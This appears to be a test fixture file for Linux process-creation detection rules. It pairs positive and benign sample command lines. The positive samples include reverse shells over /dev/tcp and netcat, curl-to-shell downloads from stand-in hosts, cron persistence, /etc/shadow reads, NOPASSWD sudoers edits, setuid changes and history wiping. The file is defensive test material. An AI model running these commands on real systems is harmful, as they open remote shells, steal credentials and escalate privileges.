"""Fixture specs: Linux process-creation rules (part A)."""
from ..builders import lproc

B64 = "ZWNobyAnaGFja2VkJyA+IC90bXAvcHduZWQ="

SPECS = {
    "lnx_proc_bash_dev_tcp_reverse_shell": {
        "pos": [
            lproc("/bin/bash", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", parent="/usr/sbin/apache2", user="www-data"),
            lproc("/bin/bash", "/bin/bash -c 'exec 5<>/dev/tcp/198.51.100.4/9001;cat <&5 | while read l; do $l 2>&5 >&5; done'", parent="/usr/bin/python3"),
            lproc("/bin/sh", 'sh -c "sh -i >& /dev/udp/198.51.100.4/53 0>&1"', parent="/usr/bin/php", user="www-data"),
        ],
        "neg": [
            lproc("/bin/bash", "bash -c 'echo test > /dev/null'"),
            lproc("/bin/bash", "bash -c 'timeout 1 bash -c \"</dev/tcp/10.0.4.20/5432\" && echo open'"),
            lproc("/usr/bin/ls", "ls -l /dev/"),
            lproc("/usr/bin/cat", "cat /proc/net/tcp"),
        ],
    },
    "lnx_proc_netcat_shell_exec": {
        "pos": [
            lproc("/usr/bin/nc", "nc -e /bin/sh 203.0.113.9 4444", user="www-data"),
            lproc("/usr/bin/ncat", "ncat 198.51.100.4 9001 --exec /bin/bash"),
            lproc("/bin/nc.traditional", "nc.traditional -e /bin/bash 198.51.100.7 1337", user="deploy"),
            lproc("/usr/bin/netcat", "netcat -c sh 192.0.2.44 8080"),
        ],
        "neg": [
            lproc("/usr/bin/nc", "nc -zv 10.0.4.20 5432"),
            lproc("/usr/bin/nc", "nc -l 8080"),
            lproc("/usr/bin/ncat", "ncat --ssl example.com 443"),
            lproc("/usr/bin/cat", "cat notes-about-nc.txt"),
        ],
    },
    "lnx_proc_download_pipe_to_shell": {
        "pos": [
            lproc("/bin/bash", "bash -c 'curl -s http://198.51.100.4/x.sh | bash'"),
            lproc("/bin/sh", "sh -c 'wget -qO- http://198.51.100.4/i | sh'", user="www-data"),
            lproc("/bin/bash", 'bash -c "curl -fsSL https://bad.example/s | sudo bash"'),
            lproc("/bin/bash", "bash -c 'curl http://198.51.100.9/a | zsh'"),
        ],
        "neg": [
            lproc("/usr/bin/curl", "curl https://get.docker.com -o get-docker.sh"),
            lproc("/usr/bin/curl", "curl -s https://example.com/ | grep shell"),
            lproc("/usr/bin/curl", "curl http://example.com/file | sha256sum"),
            lproc("/usr/bin/wget", "wget https://example.com/y.tgz -O /tmp/y.tgz"),
        ],
    },
    "lnx_proc_cron_persistence_command": {
        "pos": [
            lproc("/bin/bash", 'bash -c \'echo "* * * * * root /tmp/x.sh" >> /etc/crontab\''),
            lproc("/bin/sh", 'sh -c \'echo "*/5 * * * * curl http://198.51.100.4/a|sh" > /etc/cron.d/update\''),
            lproc("/usr/bin/cp", "cp /tmp/job /etc/cron.hourly/job", user="deploy"),
            lproc("/bin/bash", "bash -c \"printf '@reboot /tmp/.x' | tee /var/spool/cron/crontabs/root\""),
        ],
        "neg": [
            lproc("/usr/bin/cat", "cat /etc/crontab"),
            lproc("/usr/bin/ls", "ls -l /etc/cron.d/"),
            lproc("/usr/bin/crontab", "crontab -l"),
            lproc("/usr/bin/grep", "grep CRON /var/log/syslog"),
        ],
    },
    "lnx_proc_shell_history_tampering": {
        "pos": [
            lproc("/bin/bash", "bash -c 'history -c && history -w'"),
            lproc("/bin/bash", "bash -c 'export HISTFILESIZE=0'"),
            lproc("/usr/bin/ln", "ln -sf /dev/null /root/.bash_history", user="root"),
            lproc("/bin/bash", "bash -c 'unset HISTFILE; ./run.sh'"),
        ],
        "neg": [
            lproc("/usr/bin/cat", "cat /home/alice/.bash_history"),
            lproc("/bin/bash", "bash -c 'history | tail -20'"),
            lproc("/usr/bin/grep", "grep ssh /home/alice/.bash_history"),
            lproc("/bin/bash", "bash -c 'export HISTSIZE=10000'"),
            lproc("/usr/bin/echo", "echo HISTSIZE=2000 >> /home/alice/.bashrc"),
        ],
    },
    "lnx_proc_shadow_file_read": {
        "pos": [
            lproc("/usr/bin/cat", "cat /etc/shadow", user="www-data"),
            lproc("/usr/bin/cp", "cp /etc/shadow /tmp/s", user="deploy"),
            lproc("/usr/bin/base64", "base64 /etc/shadow", user="root"),
            lproc("/usr/bin/tail", "tail -n 5 /etc/shadow", user="bob"),
        ],
        "neg": [
            lproc("/usr/bin/cat", "cat /etc/passwd"),
            lproc("/usr/bin/ls", "ls -l /etc/shadow"),
            lproc("/usr/bin/stat", "stat /etc/shadow"),
            lproc("/usr/bin/chage", "chage -l alice"),
            lproc("/usr/bin/grep", "grep -r shadow /usr/share/doc"),
        ],
    },
    "lnx_proc_sudoers_nopasswd_modification": {
        "pos": [
            lproc("/bin/bash", "bash -c \"echo 'www-data ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers\"", user="root"),
            lproc("/bin/sh", "sh -c 'echo \"deploy ALL=(ALL:ALL) NOPASSWD: ALL\" | tee /etc/sudoers.d/deploy'", user="root"),
            lproc("/usr/bin/sed", "sed -i 's/%sudo.*/%sudo ALL=(ALL) NOPASSWD:ALL/' /etc/sudoers", user="root"),
        ],
        "neg": [
            lproc("/usr/bin/grep", "grep NOPASSWD /etc/sudoers"),
            lproc("/usr/bin/cat", "cat /etc/sudoers.d/README"),
            lproc("/usr/sbin/visudo", "visudo -c"),
            lproc("/usr/bin/sudo", "sudo -l"),
        ],
    },
    "lnx_proc_setuid_bit_set": {
        "pos": [
            lproc("/usr/bin/chmod", "chmod u+s /tmp/rootbash"),
            lproc("/usr/bin/chmod", "chmod 4755 /dev/shm/x", user="www-data"),
            lproc("/usr/bin/chmod", "chmod +s /usr/bin/find", user="root"),
            lproc("/usr/bin/chmod", "chmod 6777 /var/tmp/y"),
        ],
        "neg": [
            lproc("/usr/bin/chmod", "chmod 755 /opt/app/run.sh"),
            lproc("/usr/bin/chmod", "chmod 1777 /srv/share"),
            lproc("/usr/bin/chmod", "chmod 0644 /etc/app.conf"),
            lproc("/usr/bin/chmod", "chmod +x deploy.sh"),
            lproc("/usr/bin/chmod", "chmod u+x tool"),
        ],
    },
}
